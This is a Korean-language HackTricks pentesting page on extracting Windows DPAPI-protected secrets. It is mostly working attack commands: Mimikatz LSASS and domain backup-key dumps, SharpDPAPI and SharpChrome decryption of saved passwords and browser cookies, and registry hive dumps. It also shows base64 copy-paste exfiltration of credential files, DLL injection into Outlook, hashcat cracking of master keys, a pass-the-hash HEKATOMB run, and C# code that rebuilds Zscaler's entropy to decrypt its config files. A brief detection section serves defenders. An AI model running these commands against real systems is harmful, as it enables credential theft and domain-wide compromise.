# <span class="translation-source-anchor" id="dpapi---extracting-passwords"></span>DPAPI - 암호 추출

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="what-is-dpapi"></span>DPAPI란

데이터 보호 API(Data Protection API, DPAPI)는 주로 Windows 운영 체제에서 사용자 또는 시스템 비밀을 중요한 엔트로피 원천으로 활용해 **비대칭 개인 키를 대칭 암호화**하는 데 사용됩니다. 이 방식은 개발자가 사용자 로그온 비밀에서 파생된 키를 사용해 데이터를 암호화할 수 있도록 하며, 시스템 암호화의 경우 시스템의 도메인 인증 비밀에서 키를 파생하게 해 암호화를 간소화합니다. 따라서 개발자가 암호화 키를 직접 보호하고 관리할 필요가 없습니다.

DPAPI를 사용하는 가장 일반적인 방법은 **`CryptProtectData` 및 `CryptUnprotectData`** 함수를 사용하는 것입니다. 이 함수들을 사용하면 애플리케이션이 현재 로그인한 프로세스의 보안 컨텍스트를 사용해 데이터를 암호화하고 복호화할 수 있습니다. 기본적으로 데이터는 이를 암호화한 사용자 또는 시스템 컨텍스트에서만 복호화할 수 있습니다.<sup>[[2]](#references)[[3]](#references)</sup>

이 함수들은 암호화와 복호화에 사용되는 선택적 **엔트로피 매개변수**도 받습니다. 선택적 엔트로피로 보호된 데이터를 복호화하려면 암호화할 때 사용한 것과 같은 엔트로피 값이 필요합니다.<sup>[[2]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="users-key-generation"></span>사용자 키 생성

DPAPI는 사용자의 자격 증명에서 사용자별 값을 파생합니다(흔히 **사전 키**라고 함). 정확한 파생 방식은 계정과 운영 체제 버전에 따라 다릅니다. 예를 들어 Impacket은 UTF-16LE 암호의 SHA-1 다이제스트를 기반으로 하는 HMAC-SHA1 경로, 암호의 MD4/NT 해시를 기반으로 하는 경로, 그리고 Protected Users용 PBKDF2-SHA256 파생 경로를 시도합니다. 따라서 오프라인 도구는 일반 텍스트 암호나 사용 가능한 NT 해시를 통해 필요한 값을 파생할 수 있는 경우가 많습니다.<sup>[[2]](#references)[[10]](#references)</sup>

공격자가 사용자의 암호 해시를 얻을 수 있으면 다음과 같은 작업이 가능하므로 특히 중요합니다.

- 해당 사용자의 키를 사용해 **DPAPI로 암호화된 모든 데이터를 복호화**할 수 있으며, API에 접속할 필요가 없습니다.
- 유효한 DPAPI 키를 생성하기 위해 오프라인에서 **암호 크래킹**을 시도할 수 있습니다.

DPAPI는 보호된 블롭마다 새 마스터 키를 만드는 대신 사용자별로 하나 이상의 **마스터 키**를 유지합니다. 각 마스터 키에는 **GUID** (전역 고유 식별자)가 있으며, 암호화된 블롭에는 어떤 마스터 키가 이를 보호하는지 기록됩니다.<sup>[[2]](#references)</sup>

마스터 키는 **`%APPDATA%\Microsoft\Protect\<sid>\<guid>`** 디렉터리에 저장됩니다. 여기서 `{SID}`는 사용자의 보안 식별자입니다. 마스터 키 파일에는 사용자의 **사전 키**로 보호되는 값과, 도메인 사용자의 경우 **도메인 백업 키**로 보호되는 복구 값이 포함됩니다.<sup>[[2]](#references)</sup>

**마스터 키를 암호화하는 데 사용되는 도메인 키는 도메인 컨트롤러에 있으며 절대 변경되지 않습니다**. 따라서 공격자가 도메인 컨트롤러에 접근할 수 있으면 도메인 백업 키를 가져와 도메인 내 모든 사용자의 마스터 키를 복호화할 수 있습니다.<sup>[[2]](#references)</sup>

암호화된 블롭의 헤더에는 데이터를 암호화하는 데 사용된 **마스터 키의 GUID**가 들어 있습니다.

> [!TIP]
> DPAPI 암호화 블롭은 **`01 00 00 00`** 로 시작합니다.

마스터 키 찾기:

```bash
Get-ChildItem C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem C:\Users\USER\AppData\Local\Microsoft\Protect
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\{SID}
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\{SID}
```

사용자의 여러 마스터 키는 다음과 같은 형태입니다:

![DPAPI란 무엇인가 - 사용자 키 생성: 사용자의 여러 마스터 키는 다음과 같은 형태입니다](<../../images/image (1121).png>)

### <span class="translation-source-anchor" id="machinesystem-key-generation"></span>컴퓨터/시스템 키 생성

컴퓨터가 데이터를 암호화하는 데 사용하는 키입니다. **DPAPI_SYSTEM LSA 비밀**을 기반으로 하며, 이는 SYSTEM 사용자만 액세스할 수 있는 특수한 키입니다. 이 키는 컴퓨터 수준 자격 증명이나 시스템 전체 비밀처럼 시스템 자체에서 액세스해야 하는 데이터를 암호화하는 데 사용됩니다.<sup>[[2]](#references)</sup>

이 키에는 **도메인 백업이 없으므로** 로컬에서만 액세스할 수 있습니다:

- **Mimikatz**는 다음 명령을 사용해 LSA 비밀을 덤프하여 이 키에 액세스할 수 있습니다: `mimikatz lsadump::secrets`
- 이 비밀은 레지스트리에 저장되므로 관리자는 **DACL 권한을 수정하여 액세스할 수 있습니다**. 레지스트리 경로는 다음과 같습니다: `HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets\DPAPI_SYSTEM`
- 레지스트리 하이브에서 오프라인으로 추출하는 방법도 있습니다. 예를 들어 대상 컴퓨터의 관리자로서 하이브를 저장한 뒤 유출할 수 있습니다:

```cmd
reg save HKLM\SYSTEM C:\Windows\Temp\system.hiv
reg save HKLM\SECURITY C:\Windows\Temp\security.hiv
```

그런 다음 분석용 컴퓨터에서 하이브로부터 DPAPI_SYSTEM LSA 비밀을 복구하고, 이를 사용해 컴퓨터 범위 DPAPI 블롭(예: 컴퓨터에서 보호하는 애플리케이션 자격 증명이나 Wi-Fi 프로필)을 복호화합니다:

```text
mimikatz lsadump::secrets /system:C:\path\system.hiv /security:C:\path\security.hiv
# Look for the DPAPI_SYSTEM secret in the output
```

Veeam 관련 DPAPI 예시:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

### <span class="translation-source-anchor" id="protected-data-by-dpapi"></span>DPAPI로 보호되는 데이터

DPAPI로 보호되는 개인 데이터에는 다음이 포함됩니다:

- Windows 자격 증명
- Internet Explorer 및 Google Chrome의 비밀번호와 자동 완성 데이터
- Outlook 및 Windows Mail과 같은 애플리케이션의 이메일 및 내부 FTP 계정 비밀번호
- 공유 폴더, 리소스, 무선 네트워크 및 Windows 자격 증명 관리자에 저장된 비밀번호(암호화 키 포함)
- 원격 데스크톱 연결 및 .NET Passport 비밀번호, 그리고 다양한 암호화 및 인증 용도의 개인 키
- 자격 증명 관리자가 관리하는 네트워크 비밀번호와 Skype, MSN Messenger 등 CryptProtectData를 사용하는 애플리케이션의 개인 데이터
- 레지스트리 내부의 암호화된 블롭
- ...

시스템 보호 데이터에는 다음이 포함됩니다:
- Wi-Fi 비밀번호
- ...

예약된 작업의 비밀번호는 별도의 LSA 비밀 문제입니다. [비밀번호 로그온 유형](https://learn.microsoft.com/en-us/windows/win32/api/taskschd/ne-taskschd-task_logon_type)으로 등록된 작업은 로컬 관리자/SYSTEM 복구에 사용할 비밀번호를 저장할 수 있습니다. S4U 또는 대화형 토큰 작업에서는 비밀번호가 저장되었다고 단정할 수 없습니다. 작업의 주체와 로그온 유형은 실행 계정 이름만 보는 것보다 더 확실한 지표입니다.

### <span class="translation-source-anchor" id="master-key-extraction-options"></span>마스터 키 추출 옵션

- 사용자에게 도메인 관리자 권한이 있으면 **도메인 백업 키**에 액세스하여 도메인의 모든 사용자 마스터 키를 복호화할 수 있습니다:

```bash
# Mimikatz
lsadump::backupkeys /system:<DOMAIN CONTROLLER> /export

# SharpDPAPI
SharpDPAPI.exe backupkey [/server:SERVER.domain] [/file:key.pvk]
```

- 로컬 관리자 권한이 있으면 **LSASS 메모리에 액세스**하여 연결된 모든 사용자의 DPAPI 마스터 키와 SYSTEM 키를 추출할 수 있습니다.

```bash
# Mimikatz
mimikatz sekurlsa::dpapi
```

- 사용자에게 로컬 관리자 권한이 있으면 **DPAPI_SYSTEM LSA 비밀**에 액세스하여 컴퓨터 마스터 키를 복호화할 수 있습니다:

```bash
# Mimikatz
lsadump::secrets /system:DPAPI_SYSTEM /export
```

- 사용자의 비밀번호 또는 NTLM 해시를 알고 있다면 **사용자 마스터 키를 직접 복호화**할 수 있습니다:

```bash
# Mimikatz
dpapi::masterkey /in:<C:\PATH\MASTERKEY_LOCATON> /sid:<USER_SID> /password:<USER_PLAINTEXT> /protected

# SharpDPAPI
SharpDPAPI.exe masterkeys /password:PASSWORD
```

- 사용자로 세션에 로그인한 상태라면 RPC를 사용해 DC에 요청하여 **마스터 키를 복호화할 백업 키를 가져올** 수 있습니다. 로컬 관리자이고 사용자가 로그인한 상태라면, 이를 위해 **사용자의 세션 토큰을 탈취**할 수 있습니다:

```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```


## <span class="translation-source-anchor" id="list-vault"></span>Vault 목록 보기

```bash
# From cmd
vaultcmd /listcreds:"Windows Credentials" /all

# From mimikatz
mimikatz vault::list
```

## <span class="translation-source-anchor" id="access-dpapi-encrypted-data"></span>DPAPI 암호화 데이터에 액세스

### <span class="translation-source-anchor" id="find-dpapi-encrypted-data"></span>DPAPI 암호화 데이터 찾기

일반 사용자의 **보호된 파일**은 다음 위치에 있습니다:

- `C:\Users\username\AppData\Roaming\Microsoft\Protect\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Credentials\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Vault\*`
- 위 경로에서 `\Roaming\`을 `\Local\`로 바꾸는 것도 확인하세요.

열거 예시:

```bash
dir /a:h C:\Users\username\AppData\Local\Microsoft\Credentials\
dir /a:h C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

[**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)는 파일 시스템, 레지스트리 및 B64 blob에서 DPAPI 암호화 blob을 찾을 수 있습니다:<sup>[[12]](#references)</sup>

```bash
# Search blobs in the registry
search /type:registry [/path:HKLM] # Search complete registry by default

# Search blobs in folders
search /type:folder /path:C:\path\to\folder
search /type:folder /path:C:\Users\username\AppData\

# Search a blob inside a file
search /type:file /path:C:\path\to\file

# Search a blob inside B64 encoded data
search /type:base64 [/base:<base64 string>]
```

같은 저장소의 [**SharpChrome**](https://github.com/GhostPack/SharpDPAPI)을 사용하면 쿠키와 같은 민감한 데이터를 DPAPI로 복호화할 수 있습니다.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="chromiumedgeelectron-quick-recipes-sharpchrome"></span>Chromium/Edge/Electron 빠른 사용법(SharpChrome)

- 현재 사용자: 저장된 로그인 정보와 쿠키를 대화형으로 복호화합니다(사용자 컨텍스트에서 실행하면 Credential Manager에서 추가 키를 가져오므로 Chrome 127 이상에서 앱 바인딩 쿠키도 처리 가능):

```cmd
SharpChrome logins  /browser:edge  /unprotect
SharpChrome cookies /browser:chrome /format:csv /unprotect
```

- 파일만 있는 경우의 오프라인 분석: 먼저 프로필의 "Local State"에서 AES 상태 키를 추출한 다음, 이 키를 사용해 쿠키 데이터베이스를 복호화합니다:

```cmd
# Dump the AES state key from Local State (DPAPI will be used if running as the user)
SharpChrome statekeys /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Local State" /unprotect
# Copy the hex state key value (e.g., "48F5...AB") and pass it to cookies
SharpChrome cookies /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Cookies" /statekey:48F5...AB /format:json
```

- DPAPI 도메인 백업 키(PVK)와 대상 호스트의 관리자 권한이 있는 경우의 도메인 전체/원격 조사:

```cmd
SharpChrome cookies /server:HOST01 /browser:edge /pvk:BASE64
SharpChrome logins  /server:HOST01 /browser:chrome /pvk:key.pvk
```

- 사용자의 DPAPI 사전 키/자격 증명 키(LSASS에서 추출)를 보유하고 있다면 비밀번호 크래킹을 건너뛰고 프로필 데이터를 직접 복호화할 수 있습니다:

```cmd
# For SharpChrome use /prekey; for SharpDPAPI use /credkey
SharpChrome cookies /browser:edge /prekey:SHA1_HEX
SharpDPAPI.exe credentials /credkey:SHA1_HEX
```

참고
- 최신 Chrome/Edge 빌드에서는 일부 쿠키가 "App-Bound" 암호화를 사용해 저장될 수 있습니다. 추가 앱 바인딩 키가 없으면 해당 쿠키를 오프라인으로 복호화할 수 없습니다. 대상 사용자의 컨텍스트에서 SharpChrome을 실행하면 키를 자동으로 가져옵니다. 아래에 언급된 Chrome 보안 블로그 게시물을 참조하세요.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="access-keys-and-data"></span>키와 데이터에 액세스

- **SharpDPAPI를 사용해** 현재 세션의 DPAPI 암호화 파일에서 자격 증명을 가져옵니다:

```bash
# Decrypt user data
## Note that 'triage' is like running credentials, vaults, rdg and certificates
SharpDPAPI.exe [credentials|vaults|rdg|keepass|certificates|triage] /unprotect

# Decrypt machine data
SharpDPAPI.exe machinetriage 
```

- **암호화된 데이터와 guidMasterKey 등 자격 증명 정보 가져오기** <sup>[[3]](#references)</sup>

```bash
mimikatz dpapi::cred /in:C:\Users\<username>\AppData\Local\Microsoft\Credentials\28350839752B38B238E5D56FDD7891A7

[...]
guidMasterKey      : {3e90dd9e-f901-40a1-b691-84d7f647b8fe}
[...]
pbData             : b8f619[...snip...]b493fe
[..]
```

- **마스터키 액세스**:

RPC를 사용해 **도메인 백업 키**를 요청하고 사용자 마스터키를 복호화합니다:
```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```

**SharpDPAPI** 도구는 마스터키 복호화를 위한 다음 인수도 지원합니다(도메인 백업 키를 가져오려면 `/rpc`, 평문 암호를 사용하려면 `/password`, DPAPI 도메인 개인 키 파일을 지정하려면 `/pvk`를 사용할 수 있습니다...):<sup>[[12]](#references)</sup>

```
/target:FILE/folder     -   triage a specific masterkey, or a folder full of masterkeys (otherwise triage local masterkeys)
/pvk:BASE64...          -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk            -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X             -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X                 -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X              -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                    -   decrypt the target user's masterkeys by asking domain controller to do so
/server:SERVER          -   triage a remote server, assuming admin access
/hashes                 -   output usermasterkey file 'hashes' in JTR/Hashcat format (no decryption)
```

- **마스터키를 사용해 데이터 복호화**:

```bash
# Mimikatz
dpapi::cred /in:C:\path\to\encrypted\file /masterkey:<MASTERKEY>

# SharpDPAPI
SharpDPAPI.exe /target:<FILE/folder> /ntlm:<NTLM_HASH>
```

**SharpDPAPI** 도구는 `credentials|vaults|rdg|keepass|triage|blob|ps` 복호화를 위한 다음 인수도 지원합니다(도메인 백업 키를 가져오려면 `/rpc`, 평문 암호를 사용하려면 `/password`를 사용할 수 있으며, DPAPI 도메인 개인 키 파일을 지정하려면 `/pvk`, 현재 사용자의 세션을 사용하려면 `/unprotect`를 사용할 수 있습니다...):<sup>[[12]](#references)</sup>

```
Decryption:
/unprotect          -   force use of CryptUnprotectData() for 'ps', 'rdg', or 'blob' commands
/pvk:BASE64...      -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk        -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X         -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X             -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X          -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                -   decrypt the target user's masterkeys by asking domain controller to do so
GUID1:SHA1 ...      -   use a one or more GUID:SHA1 masterkeys for decryption
/mkfile:FILE        -   use a file of one or more GUID:SHA1 masterkeys for decryption

Targeting:
/target:FILE/folder -   triage a specific 'Credentials','.rdg|RDCMan.settings', 'blob', or 'ps' file location, or 'Vault' folder
/server:SERVER      -   triage a remote server, assuming admin access
                        Note: must use with /pvk:KEY or /password:X
                        Note: not applicable to 'blob' or 'ps' commands
```

- DPAPI 사전 키/자격 증명 키를 직접 사용(암호 불필요)

LSASS를 덤프할 수 있다면 Mimikatz에서 로그온별 DPAPI 키를 가져올 수 있는 경우가 많습니다. 이 키를 사용하면 평문 암호를 몰라도 사용자의 마스터키를 복호화할 수 있습니다. 이 값을 도구에 직접 전달하세요:

```cmd
# SharpDPAPI accepts the "credkey" (domain or local SHA1)
SharpDPAPI.exe triage /credkey:SHA1_HEX

# SharpChrome accepts the same value as a "prekey"
SharpChrome logins /browser:edge /prekey:SHA1_HEX
```


- **현재 사용자 세션**을 사용해 데이터 복호화:

```bash
# Mimikatz
dpapi::blob /in:C:\path\to\encrypted\file /unprotect

# SharpDPAPI
SharpDPAPI.exe blob /target:C:\path\to\encrypted\file /unprotect
```

---

### <span class="translation-source-anchor" id="offline-decryption-with-impacket-dpapipy"></span>Impacket dpapi.py를 사용한 오프라인 복호화

피해 사용자 SID와 암호(또는 NT 해시)가 있으면 Impacket의 dpapi.py를 사용해 DPAPI 마스터키와 Credential Manager 블롭을 완전히 오프라인에서 복호화할 수 있습니다.<sup>[[10]](#references)[[11]](#references)</sup>

- 디스크에서 아티팩트 식별:
  - Credential Manager 블롭: %APPDATA%\Microsoft\Credentials\<hex>
  - 일치하는 마스터키: %APPDATA%\Microsoft\Protect\<SID>\{GUID}

- 파일 전송 도구가 불안정하다면 호스트에서 파일을 base64로 인코딩한 뒤 출력을 복사합니다:

```powershell
# Base64-encode files for copy/paste exfil
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Credentials\C8D69E...B9"))
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Protect\<SID>\556a2412-1275-4ccf-b721-e6a0b4f90407"))
```

- 사용자의 SID와 암호/해시로 마스터키 복호화:

```bash
# Plaintext password
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -password 'UserPassword!'

# Or with NT hash
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -key 0x<NTLM_HEX>
```

- 복호화한 마스터키를 사용해 자격 증명 블롭 복호화:

```bash
python3 dpapi.py credential -file C8D69EBE9A43E9DEBF6B5FBD48B521B9 -key 0x<MASTERKEY_HEX>
# Expect output like: Type=CRED_TYPE_DOMAIN_PASSWORD; Target=Domain:target=DOMAIN
# Username=<user> ; Password=<cleartext>
```

이 작업 흐름을 통해 Windows Credential Manager를 사용하는 앱이 저장한 도메인 자격 증명, 관리 계정(예: `*_adm`)을 복구하는 경우가 많습니다.

---

### <span class="translation-source-anchor" id="handling-optional-entropy-third-party-entropy"></span>선택적 엔트로피(“타사 엔트로피”) 처리

일부 애플리케이션은 `CryptProtectData`에 추가 **엔트로피** 값을 전달합니다. 이 값이 없으면 올바른 마스터키를 알고 있어도 블롭을 복호화할 수 없습니다. 따라서 이러한 방식으로 보호된 자격 증명을 대상으로 할 때는 엔트로피를 확보하는 것이 필수적입니다(예: Microsoft Outlook, 일부 VPN 클라이언트).

[**EntropyCapture**](https://github.com/SpecterOps/EntropyCapture)(2022)는 대상 프로세스 내부의 DPAPI 함수를 후킹하고 전달되는 선택적 엔트로피를 투명하게 기록하는 사용자 모드 DLL입니다. `outlook.exe` 또는 `vpnclient.exe`와 같은 프로세스에 **DLL 삽입** 모드로 EntropyCapture를 실행하면 각 엔트로피 버퍼를 호출 프로세스 및 블롭에 연결하는 파일이 출력됩니다. 캡처한 엔트로피는 나중에 데이터를 복호화할 때 **SharpDPAPI** (`/entropy:`) 또는 **Mimikatz** (`/entropy:<file>`)에 제공할 수 있습니다.<sup>[[6]](#references)</sup>

```powershell
# Inject EntropyCapture into the current user's Outlook
InjectDLL.exe -pid (Get-Process outlook).Id -dll EntropyCapture.dll

# Later decrypt a credential blob that required entropy
SharpDPAPI.exe blob /target:secret.cred /entropy:entropy.bin /ntlm:<hash>
```


### <span class="translation-source-anchor" id="cracking-masterkeys-offline-hashcat--dpapisnoop"></span>마스터키 오프라인 크래킹(Hashcat 및 DPAPISnoop)

Microsoft는 Windows 10 v1607(2016)부터 **컨텍스트 3** 마스터키 형식을 도입했습니다. `hashcat` v6.2.6(2023년 12월)에는 해시 모드 **22100** (DPAPI 마스터키 v1 컨텍스트 )이 추가되었으며, **22101** (컨텍스트 1) 및 **22102** (컨텍스트 3)를 사용하면 마스터키 파일에서 GPU 가속으로 사용자 암호를 직접 크래킹할 수 있습니다. 따라서 공격자는 대상 시스템과 상호작용하지 않고 사전 대입 공격이나 무차별 대입 공격을 수행할 수 있습니다.<sup>[[7]](#references)</sup>

`DPAPISnoop`(2024)은 이 과정을 자동화합니다:

```bash
# Parse a whole Protect folder, generate hashcat format and crack
DPAPISnoop.exe masterkey-parse C:\Users\bob\AppData\Roaming\Microsoft\Protect\<sid> --mode hashcat --outfile bob.hc
hashcat -m 22102 bob.hc wordlist.txt -O -w4
```

이 도구는 Credential 및 Vault 블롭도 파싱하고, 크래킹한 키로 복호화한 뒤 평문 암호를 내보낼 수 있습니다.<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="access-other-machine-data"></span>다른 컴퓨터의 데이터에 액세스하기

**SharpDPAPI 및 SharpChrome**에서는 **`/server:HOST`** 옵션을 지정해 원격 컴퓨터의 데이터에 액세스할 수 있습니다. 물론 해당 컴퓨터에 액세스할 수 있어야 하며, 다음 예시에서는 **도메인 백업 암호화 키를 알고 있다고 가정합니다**]:

```bash
SharpDPAPI.exe triage /server:HOST /pvk:BASE64
SharpChrome cookies /server:HOST /pvk:BASE64
```

### <span class="translation-source-anchor" id="ssrs-report-server-database-connection"></span>SSRS 보고서 서버 데이터베이스 연결

SQL Server Reporting Services(SSRS) 호스트의 `RSReportServer.config`에는 보고서 서버 데이터베이스용 암호화된 `<Dsn>`이 포함될 수 있습니다.<sup>[[15]](#references)</sup> SSRS는 이러한 연결 설정을 **로컬 컴퓨터 수준 키**로 보호합니다. 외부 보고서 데이터 원본의 자격 증명은 대신 대칭 키를 사용해 보고서 서버 데이터베이스에서 암호화됩니다.<sup>[[14]](#references)</sup>

보고된 사례에서 공격자는 `Dsn`을 추출하고, Base64 디코딩한 바이트를 `ProtectedData.Unprotect` 및 `LocalMachine` 범위로 복호화하려고 했습니다.<sup>[[13]](#references)</sup>

보호가 적용된 컴퓨터에서 SSRS 구성 파일을 읽을 수 있다면 실제 인스턴스 경로를 찾아 값을 확인하세요. 예시 경로는 SSRS 2017 이상에 해당하며, 컴퓨터 수준 보호에는 SSRS 서비스 계정 컨텍스트가 필요하지 않습니다.<sup>[[14]](#references)[[15]](#references)</sup>

```powershell
$path = 'C:\Program Files\Microsoft SQL Server Reporting Services\SSRS\ReportServer\rsreportserver.config'
$config = Get-Content $path -Raw
$b64 = [regex]::Match($config, '<Dsn>([^<]+)</Dsn>').Groups[1].Value
$blob = [Convert]::FromBase64String($b64)
$plain = [Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'LocalMachine')
[Text.Encoding]::UTF8.GetString($plain)
```

`Dsn`이 비어 있거나 없으면 이 방법으로 복호화할 내용이 없습니다.<sup>[[15]](#references)</sup> 복호화된 연결 문자열에 재사용 가능한 암호가 반드시 포함되는 것은 **아닙니다** . SSRS는 서비스 계정을 사용할 수 있고, 구성된 도메인 계정에는 별도의 `LogonUser`, `LogonDomain` 및 `LogonCred` 설정이 있을 수 있습니다.<sup>[[15]](#references)</sup> 암호화된 값만 다른 컴퓨터로 복사해도 해당 컴퓨터에 원래 호스트의 보호 키가 제공되지는 않습니다.<sup>[[14]](#references)</sup>

다른 SQL Server 액세스 경로는 [MSSQL 침투 테스트](../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/)를 참조하세요.

## <span class="translation-source-anchor" id="other-tools"></span>기타 도구

### HEKATOMB

[**HEKATOMB**](https://github.com/Processus-Thief/HEKATOMB)는 LDAP 디렉터리에서 모든 사용자와 컴퓨터를 추출하고 RPC를 통해 도메인 컨트롤러 백업 키를 추출하는 과정을 자동화하는 도구입니다. 이 스크립트는 모든 컴퓨터의 IP 주소를 확인한 다음 각 컴퓨터에서 smbclient를 실행해 모든 사용자의 DPAPI 블롭을 가져와 도메인 백업 키로 전부 복호화합니다.

`python3 hekatomb.py -hashes :ed0052e5a66b1c8e942cc9481a50d56 DOMAIN.local/administrator@10.0.0.1 -debug -dnstcp`

LDAP에서 추출한 컴퓨터 목록을 이용하면 미리 알지 못했던 경우에도 모든 서브넷을 찾을 수 있습니다!

### <span class="translation-source-anchor" id="donpapi-2x-2024-05"></span>DonPAPI 2.x(2024-05)

[**DonPAPI**](https://github.com/login-securite/DonPAPI)는 DPAPI로 보호된 비밀을 자동으로 덤프할 수 있습니다. 2.x 릴리스에는 다음 기능이 추가되었습니다:<sup>[[9]](#references)</sup>

* 수백 개 호스트에서 블롭 병렬 수집
* **컨텍스트 3** 마스터키 파싱 및 Hashcat 크래킹 자동 연동
* Chrome의 ‘App-Bound’ 암호화 쿠키 지원(다음 섹션 참조)
* 엔드포인트를 반복적으로 폴링하고 새로 생성된 블롭의 차이를 확인하는 새로운 **`--snapshot`** 모드 

### DPAPISnoop

[**DPAPISnoop**](https://github.com/Leftp/DPAPISnoop)은 마스터키/자격 증명/볼트 파일을 파싱해 Hashcat/JtR 형식으로 출력하고, 선택적으로 크래킹을 자동 실행할 수 있는 C# 파서입니다. Windows 11 24H1까지의 컴퓨터 및 사용자 마스터키 형식을 완벽하게 지원합니다.<sup>[[8]](#references)</sup>


## <span class="translation-source-anchor" id="common-detections"></span>일반적인 탐지 항목

- `C:\Users\*\AppData\Roaming\Microsoft\Protect\*`, `C:\Users\*\AppData\Roaming\Microsoft\Credentials\*` 및 기타 DPAPI 관련 디렉터리의 파일에 대한 액세스.
    - 특히 **C$** 또는 **ADMIN$** 와 같은 네트워크 공유를 통한 액세스.
- LSASS 메모리에 액세스하거나 마스터키를 덤프하기 위해 **Mimikatz**, **SharpDPAPI** 또는 유사한 도구를 사용하는 행위.
- 이벤트 **4662**: *개체에 대한 작업이 수행됨* – **`BCKUPKEY`** 개체에 대한 액세스와 연관 지을 수 있습니다.
- 프로세스가 *SeTrustedCredManAccessPrivilege* (자격 증명 관리자)를 요청할 때 발생하는 이벤트 **4673/4674**

---
### <span class="translation-source-anchor" id="2023-2025-vulnerabilities--ecosystem-changes"></span>2023~2025년 취약점 및 생태계 변화

* **CVE-2023-36004 – Windows DPAPI 보안 채널 스푸핑** (2023년 11월). 네트워크에 액세스할 수 있는 공격자는 도메인 구성원이 악성 DPAPI 백업 키를 가져오도록 속여 사용자 마스터키를 복호화할 수 있습니다. 2023년 11월 누적 업데이트에서 패치되었습니다. 관리자는 도메인 컨트롤러와 워크스테이션에 최신 패치가 모두 적용되었는지 확인해야 합니다.<sup>[[4]](#references)</sup>
* **Chrome 127의 ‘App-Bound’ 쿠키 암호화** (2024년 7월)는 기존의 DPAPI 전용 보호를 사용자의 **자격 증명 관리자**에 저장되는 추가 키로 대체했습니다. 이제 쿠키를 오프라인에서 복호화하려면 DPAPI 마스터키와 **GCM으로 래핑된 앱 바인딩 키**가 모두 필요합니다. SharpChrome v2.3 및 DonPAPI 2.x는 사용자 컨텍스트로 실행할 때 추가 키를 복구할 수 있습니다.<sup>[[5]](#references)</sup>


### <span class="translation-source-anchor" id="case-study-zscaler-client-connector--custom-entropy-derived-from-sid"></span>사례 연구: Zscaler Client Connector – SID에서 파생된 사용자 지정 엔트로피

Zscaler Client Connector는 여러 구성 파일을 `C:\ProgramData\Zscaler` 아래에 저장합니다(예: `config.dat`, `users.dat`, `*.ztc`, `*.mtt`, `*.mtc`, `*.mtp`).  각 파일은 **DPAPI(컴퓨터 범위)** 로 암호화되지만, 공급업체는 디스크에 저장하는 대신 *런타임에 계산되는* **사용자 지정 엔트로피**를 제공합니다.<sup>[[1]](#references)</sup>

엔트로피는 다음 두 요소로부터 재구성됩니다:

1. `ZSACredentialProvider.dll`에 내장된 하드코딩된 비밀 값.
2. 구성이 속한 Windows 계정의 **SID**입니다.

DLL에 구현된 알고리즘은 다음과 같습니다.

```csharp
byte[] secret = Encoding.UTF8.GetBytes(HARDCODED_SECRET);
byte[] sid    = Encoding.UTF8.GetBytes(CurrentUserSID);

// XOR the two buffers byte-by-byte
byte[] tmp = new byte[secret.Length];
for (int i = 0; i < secret.Length; i++)
    tmp[i] = (byte)(sid[i] ^ secret[i]);

// Split in half and XOR both halves together to create the final entropy buffer
byte[] entropy = new byte[tmp.Length / 2];
for (int i = 0; i < entropy.Length; i++)
    entropy[i] = (byte)(tmp[i] ^ tmp[i + entropy.Length]);
```

비밀값은 디스크에서 읽을 수 있는 DLL에 포함되어 있으므로, **SYSTEM 권한을 가진 로컬 공격자는 누구나 모든 SID에 대한 엔트로피를 다시 생성**하고 오프라인에서 블롭을 복호화할 수 있습니다.

```csharp
byte[] blob = File.ReadAllBytes(@"C:\ProgramData\Zscaler\<SID>++config.dat");
byte[] clear = ProtectedData.Unprotect(blob, RebuildEntropy(secret, sid), DataProtectionScope.LocalMachine);
